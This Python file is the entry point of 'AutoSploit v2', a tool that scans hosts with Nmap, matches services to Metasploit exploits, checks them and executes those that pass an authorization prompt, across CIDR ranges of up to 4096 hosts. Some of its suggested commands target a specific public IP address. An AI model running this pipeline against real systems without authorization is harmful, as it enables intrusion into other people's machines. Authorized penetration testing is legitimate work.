"""CLI entrypoint and 4-stage orchestrator for AutoSploit v2."""

from __future__ import annotations

import argparse
import json
import os
import sys
import traceback
from datetime import datetime, timezone
from pathlib import Path
from typing import Any

from core.auth import select_authorized_verdicts
from core.models import (
    CandidateModule,
    HostTarget,
    PipelineConfig,
    PortService,
    VerificationVerdict,
)
from core.targets import TargetInputError, resolve_targets
from scanner.matcher import StrictCandidateMatcher
from scanner.nmap_runner import IterativeNmapScanner
from ui.progress import (
    console,
    print_candidates_table,
    print_intel_table,
    print_verdicts_table,
    print_warning,
    stage1_discovery,
    stage3_matching,
    stage4_verification,
)
from verifier.msf_runner import MetasploitRunner, discover_msf_modules
from verifier.module_metadata import discover_msf_module_metadata


DEFAULT_CONFIG_PATH = Path(__file__).resolve().parent / "config" / "defaults.json"
DEFAULT_STATE_DIR = Path.home() / ".local" / "state" / "autosploit_v2"


def load_config(
    config_path: str | Path = DEFAULT_CONFIG_PATH,
    explicit: bool = False,
) -> dict[str, Any]:
    """Load JSON configuration defaults if present, warning if an explicit file is missing/invalid."""
    path = Path(config_path).expanduser()
    if not path.exists():
        if explicit:
            print_warning(
                f"Config file '{path}' was not found; continuing with built-in defaults.",
                [
                    "sudo ./start.sh -t 127.0.0.1",
                    "sudo ./start.sh -t 127.0.0.1 --config config/defaults.json",
                ],
            )
        return {}
    if path.is_dir():
        print_warning(
            f"Config path '{path}' is a directory, not a JSON file; continuing with built-in defaults.",
            ["sudo ./start.sh -t 127.0.0.1 --config config/defaults.json"],
        )
        return {}
    try:
        data = json.loads(path.read_text(encoding="utf-8"))
        if not isinstance(data, dict):
            print_warning(
                f"Config file '{path}' must contain a JSON object; continuing with built-in defaults.",
                ["sudo ./start.sh -t 127.0.0.1 --config config/defaults.json"],
            )
            return {}
        return data
    except (OSError, json.JSONDecodeError) as exc:
        print_warning(
            f"Could not read or parse config file '{path}' ({exc}); continuing with built-in defaults.",
            ["sudo ./start.sh -t 127.0.0.1 --config config/defaults.json"],
        )
        return {}


def validate_port_spec(value: str) -> str:
    """Validate Nmap TCP port lists/ranges without allowing malformed or out-of-range values."""
    if not value or not value.strip():
        raise argparse.ArgumentTypeError("port specification cannot be empty")

    for item in value.split(","):
        item = item.strip()
        if not item:
            raise argparse.ArgumentTypeError("empty item in port specification")
        parts = item.split("-")
        if len(parts) not in (1, 2) or any(not part.isdigit() for part in parts):
            raise argparse.ArgumentTypeError(
                f"invalid port item '{item}'; use ports, ranges, or comma-separated combinations"
            )
        start = int(parts[0])
        end = int(parts[-1])
        if not 1 <= start <= 65535 or not 1 <= end <= 65535:
            raise argparse.ArgumentTypeError("ports must be between 1 and 65535")
        if start > end:
            raise argparse.ArgumentTypeError(f"invalid descending port range '{item}'")

    return value.strip()


def parse_args(argv: list[str] | None = None) -> argparse.Namespace:
    parser = argparse.ArgumentParser(
        prog="autosploit",
        description=(
            "AutoSploit v2 — modular reconnaissance, candidate matching, "
            "and Metasploit verification."
        ),
        formatter_class=lambda prog: argparse.HelpFormatter(
            prog, width=100, max_help_position=32
        ),
    )

    targets = parser.add_argument_group("Target selection")
    targets.add_argument(
        "-t", "--target", nargs="+", default=[],
        help="Target IP, hostname, comma-separated list, or CIDR.",
    )
    targets.add_argument(
        "-T", "--targets-file", default="",
        help="File containing targets (IPs, hostnames, or CIDRs; '#' comments allowed).",
    )
    targets.add_argument(
        "--max-hosts", type=int, default=4096,
        help="Maximum expanded hosts allowed from CIDR ranges (default: 4096).",
    )
    targets.add_argument(
        "-p", "--ports", type=validate_port_spec, default=None,
        help="Ports to scan (e.g. 22,80,443 or 1-1024 or 22,80,8000-8100; default: top 1000).",
    )

    msf = parser.add_argument_group("Metasploit configuration")
    msf.add_argument(
        "--modules-file", default="",
        help="Optional file listing Metasploit module paths (one per line).",
    )
    msf.add_argument(
        "--msf-path", default="",
        help="Path to msfconsole binary (overrides PATH and defaults).",
    )
    msf.add_argument(
        "--ruby-exec", action="store_true",
        help="Execute msfconsole via 'ruby <msfconsole>'.",
    )
    msf.add_argument(
        "--sudo", action="store_true",
        help="Prefix Metasploit invocations with 'sudo -n'.",
    )
    msf.add_argument(
        "--workspace", default="",
        help="Metasploit workspace name (default: 'default').",
    )
    msf.add_argument(
        "--lhost", default="",
        help="Local listener IP, if needed.",
    )
    msf.add_argument(
        "--lport", type=int, default=4444,
        help="Local listener port (default: 4444).",
    )

    matching = parser.add_argument_group("Matching")
    matching.add_argument(
        "--max-candidates-per-service", type=int, default=5,
        help="Maximum ranked candidates retained per service (default: 5).",
    )
    matching.add_argument(
        "--min-score", type=float, default=1.0,
        help="Minimum match score required to keep a candidate (default: 1.0).",
    )

    run = parser.add_argument_group("Run controls")
    run.add_argument(
        "--dry-run", action="store_true",
        help="Skip live Metasploit checks and execution.",
    )
    run.add_argument(
        "-y", "--yes", action="store_true",
        help="Non-interactive authorization mode.",
    )

    output = parser.add_argument_group("Output and configuration")
    output.add_argument(
        "--report-dir", default="",
        help="Directory for session JSON reports.",
    )
    output.add_argument(
        "--config", default=str(DEFAULT_CONFIG_PATH),
        help="Path to JSON configuration file.",
    )
    return parser.parse_args(argv)

def _load_modules(modules_file: str, msf_path: str, ruby_exec: bool) -> list[str]:  # noqa: ARG001
    if modules_file:
        path = Path(modules_file).expanduser()
        if not path.exists():
            print_warning(
                f"Modules file '{path}' was not found; falling back to discovered Metasploit modules.",
                [
                    "sudo ./start.sh -t 127.0.0.1",
                    'printf "exploit/linux/ssh/example\\n" > modules.txt && sudo ./start.sh -t 127.0.0.1 --modules-file modules.txt',
                ],
            )
            return discover_msf_modules()

        if path.is_dir():
            print_warning(
                f"Modules path '{path}' is a directory, not a file; falling back to discovered Metasploit modules.",
                [
                    "sudo ./start.sh -t 127.0.0.1",
                    "sudo ./start.sh -t 127.0.0.1 --modules-file modules.txt",
                ],
            )
            return discover_msf_modules()

        try:
            raw_lines = path.read_text(encoding="utf-8", errors="replace").splitlines()
        except OSError as exc:
            print_warning(
                f"Could not read modules file '{path}' ({exc}); falling back to discovered Metasploit modules.",
                ["sudo ./start.sh -t 127.0.0.1 --modules-file modules.txt"],
            )
            return discover_msf_modules()

        modules: list[str] = []
        for line in raw_lines:
            cleaned = line.split("#", 1)[0].strip()
            if cleaned and cleaned not in modules:
                modules.append(cleaned)
        if modules:
            return modules

        print_warning(
            f"Modules file '{path}' contains no module entries; falling back to discovered Metasploit modules.",
            [
                'printf "exploit/linux/ssh/example\\n" > modules.txt && sudo ./start.sh -t 127.0.0.1 --modules-file modules.txt',
                "sudo ./start.sh -t 127.0.0.1",
            ],
        )
    return discover_msf_modules()


def _print_consolidated_intel(targets: list[HostTarget]) -> None:
    print_intel_table(targets)


def _print_candidates(candidates: list[CandidateModule]) -> None:
    print_candidates_table(candidates)


def _print_verdicts(verdicts: list[VerificationVerdict]) -> None:
    print_verdicts_table(verdicts)


def _write_session_report(
    report_dir: Path,
    workspace: str,
    targets: list[HostTarget],
    candidates: list[CandidateModule],
    verdicts: list[VerificationVerdict],
    executions: list[dict[str, Any]],
    dry_run: bool,
) -> Path:
    out_dir = report_dir / workspace
    out_dir.mkdir(parents=True, exist_ok=True)
    ts = datetime.now(timezone.utc).strftime("%Y%m%dT%H%M%SZ")
    report_path = out_dir / f"report_{ts}.json"

    payload = {
        "timestamp_utc": ts,
        "workspace": workspace,
        "dry_run": dry_run,
        "hosts": [
            {
                "ip": h.ip,
                "hostname": getattr(h, "hostname", ""),
                "os_name": getattr(h, "os_name", ""),
                "services": [
                    {
                        "port": s.port,
                        "protocol": getattr(s, "protocol", "tcp"),
                        "service_name": getattr(s, "service_name", ""),
                        "product": getattr(s, "product", ""),
                        "version": getattr(s, "version", ""),
                        "category": getattr(s, "category", ""),
                    }
                    for s in (getattr(h, "services", None) or [])
                ],
            }
            for h in targets
        ],
        "candidates": [
            {
                "target_ip": c.target_ip,
                "port": c.port,
                "protocol": c.protocol,
                "module": c.module,
                "score": c.score,
                "cves": list(getattr(c, "cves", None) or []),
            }
            for c in candidates
        ],
        "verdicts": [
            {
                "target_ip": v.candidate.target_ip,
                "port": v.candidate.port,
                "protocol": v.candidate.protocol,
                "module": v.candidate.module,
                "status": v.status.value if hasattr(v.status, "value") else str(v.status),
                "confidence": v.confidence,
                "method": v.method,
                "summary": v.summary,
                "evidence": v.evidence,
            }
            for v in verdicts
        ],
        "executions": executions,
    }
    report_path.write_text(json.dumps(payload, indent=2), encoding="utf-8")
    return report_path


def run_pipeline(args: argparse.Namespace) -> int:
    explicit_config = str(Path(args.config).expanduser()) != str(DEFAULT_CONFIG_PATH)
    cfg = load_config(args.config, explicit=explicit_config)

    if args.max_hosts <= 0:
        print_warning(
            f"--max-hosts must be greater than 0 (got {args.max_hosts}).",
            [
                "sudo ./start.sh -t 192.168.1.0/28 --max-hosts 16",
                "sudo ./start.sh -t 127.0.0.1",
            ],
        )
        return 2

    try:
        targets = resolve_targets(
            cli_targets=args.target,
            targets_file=args.targets_file or None,
            max_hosts=args.max_hosts,
        )
    except TargetInputError as exc:
        print_warning(exc.warning, exc.examples)
        return 2

    if not targets:
        print_warning(
            "No valid targets provided.",
            [
                "sudo ./start.sh -t 127.0.0.1",
                "sudo ./start.sh -t 192.168.1.0/24",
                'printf "127.0.0.1\\n" > targets.txt && sudo ./start.sh -T targets.txt',
            ],
        )
        return 2

    workspace = args.workspace or cfg.get("workspace") or "default"
    msf_path = args.msf_path or cfg.get("msf_path") or os.environ.get("MSFCONSOLE_PATH", "")
    ruby_exec = bool(args.ruby_exec or cfg.get("ruby_exec", False))
    lhost = args.lhost or cfg.get("lhost") or os.environ.get("LHOST", "")
    lport = int(args.lport or cfg.get("lport") or os.environ.get("LPORT", "4444"))
    report_dir = Path(args.report_dir or cfg.get("report_dir") or DEFAULT_STATE_DIR).expanduser()

    state: dict[str, Any] = {"workspace": workspace}

    # Stage 1 & Stage 2: Discovery, deep service/script probing, and clue follow-ups
    scanner = IterativeNmapScanner()
    target_ips = [t.ip for t in targets]

    # Both stages run inside scanner.run_pipeline(); we wrap them in a single spinner
    # and feed on_progress messages into the detail field.
    with stage1_discovery(len(targets)) as (prog, task):
        prog.update(task, detail=f"{len(targets)} target(s) queued")

        def _on_progress(msg: str) -> None:
            prog.update(task, detail=msg.strip())

        targets_by_ip = scanner.run_pipeline(target_ips, on_progress=_on_progress, ports=args.ports)

    responsive_hosts = list(targets_by_ip.values())
    open_port_count = sum(
        1 for h in responsive_hosts for s in h.ports.values() if s.state == "open"
    )
    console.print(
        f"[ok]✔[/ok] Stage 1–2 complete: "
        f"[bold]{len(responsive_hosts)}[/bold] host(s), "
        f"[bold]{open_port_count}[/bold] open port(s)"
    )

    state["targets"] = responsive_hosts
    _print_consolidated_intel(responsive_hosts)

    if not responsive_hosts or open_port_count == 0:
        print_warning(
            "No live hosts with open ports were detected during discovery.",
            [
                "sudo ./start.sh -t 127.0.0.1",
                "sudo ./start.sh -t 192.168.1.0/28",
            ],
        )

    # ── Stage 3: Candidate matching & ranking ────────────────────────────────
    modules = _load_modules(args.modules_file, msf_path=msf_path, ruby_exec=ruby_exec)
    module_metadata = discover_msf_module_metadata(modules, msf_path=msf_path)
    console.print(
        f"[dim]Loaded local metadata for {len(module_metadata)}/{len(modules)} Metasploit modules.[/dim]"
    )
    matcher = StrictCandidateMatcher(max_candidates_per_port=args.max_candidates_per_service)
    all_services = [
        (host, svc)
        for host in responsive_hosts
        for svc in host.ports.values()
        if svc.state == "open"
    ]
    candidates: list[CandidateModule] = []
    with stage3_matching(len(all_services)) as (prog, task):
        for host, svc in all_services:
            prog.update(task, detail=f"{host.ip}:{svc.port} — {len(modules)} modules")
            matched = matcher.match_port(host, svc, modules, module_metadata=module_metadata)
            candidates.extend(matched)
            prog.advance(task)
        prog.update(task, detail=f"{len(candidates)} candidate(s) found")

    # Apply minimum-score filter after matching
    min_score = float(args.min_score)
    if min_score > 0:
        candidates = [c for c in candidates if c.score >= min_score]

    if open_port_count > 0 and not candidates:
        print_warning(
            f"No exploit candidates met --min-score ({min_score}) for the discovered services.",
            [
                "sudo ./start.sh -t 41.70.89.13 --min-score 0",
                "sudo ./start.sh -t 41.70.89.13 --dry-run",
            ],
        )

    state["candidates"] = candidates
    _print_candidates(candidates)

    # ── Stage 4: Verification, authorization gate, and execution ────────────
    msf = MetasploitRunner(
        msf_path=msf_path,
        ruby_exec=ruby_exec,
        workspace=workspace,
        lhost=lhost,
        lport=lport,
        use_sudo=getattr(args, "sudo", False),
    )
    if not args.dry_run:
        ok, detail = msf.preflight_check()
        if not ok:
            print_warning(
                f"Metasploit preflight check failed: {detail}",
                [
                    "sudo ./start.sh -t 127.0.0.1 --dry-run",
                    "sudo ./start.sh -t 127.0.0.1 --msf-path /usr/bin/msfconsole",
                ],
            )
            return 3
        console.print(f"[ok][4/4] msfconsole ready:[/ok] {detail}")

    host_by_ip = {h.ip: h for h in responsive_hosts}
    svc_by_key: dict[tuple[str, int, str], PortService] = {}
    for h in responsive_hosts:
        for s in h.ports.values():
            svc_by_key[(h.ip, s.port, s.protocol)] = s

    verdicts: list[VerificationVerdict] = []
    with stage4_verification(len(candidates)) as (prog, task):
        for cand in candidates:
            prog.update(task, detail=f"{cand.target_ip}:{cand.port} → {cand.module}")
            verdict = msf.verify_candidate(
                candidate=cand,
                target=host_by_ip.get(cand.target_ip),
                service=svc_by_key.get((cand.target_ip, cand.port, cand.protocol)),
                dry_run=args.dry_run,
            )
            status_val = verdict.status.value if hasattr(verdict.status, "value") else str(verdict.status)
            prog.update(task, detail=f"{cand.target_ip}:{cand.port} → {status_val}")
            prog.advance(task)
            verdicts.append(verdict)

    state["verdicts"] = verdicts
    _print_verdicts(verdicts)

    authorized = select_authorized_verdicts(
        verdicts,
        config=PipelineConfig(dry_run=args.dry_run, non_interactive=args.yes),
    )
    executions: list[dict[str, Any]] = []
    for verdict in authorized:
        exec_result = msf.execute_authorized_exploit(verdict=verdict, dry_run=args.dry_run)
        executions.append(exec_result)

    report_path = _write_session_report(
        report_dir=report_dir,
        workspace=workspace,
        targets=responsive_hosts,
        candidates=candidates,
        verdicts=verdicts,
        executions=executions,
        dry_run=args.dry_run,
    )
    console.print(f"\n[ok]✔ Session report saved to[/ok] {report_path}")
    return 0


def main(argv: list[str] | None = None) -> int:
    try:
        args = parse_args(argv)
        return run_pipeline(args)
    except KeyboardInterrupt:
        # Conventional shell status for SIGINT; context managers and subprocess
        # cleanup run while the exception unwinds.
        console.print("\nInterrupted by user (Ctrl+C). Shutting down cleanly.", style="bold yellow")
        return 130
    except Exception as exc:
        console.print(f"\nAutoSploit stopped safely: {exc}", style="bold red")
        if os.environ.get("AUTOSPLOIT_DEBUG", "").lower() in {"1", "true", "yes"}:
            traceback.print_exc(file=sys.stderr)
        else:
            console.print("Set AUTOSPLOIT_DEBUG=1 to display the traceback.", style="dim")
        return 1


if __name__ == "__main__":
    raise SystemExit(main())
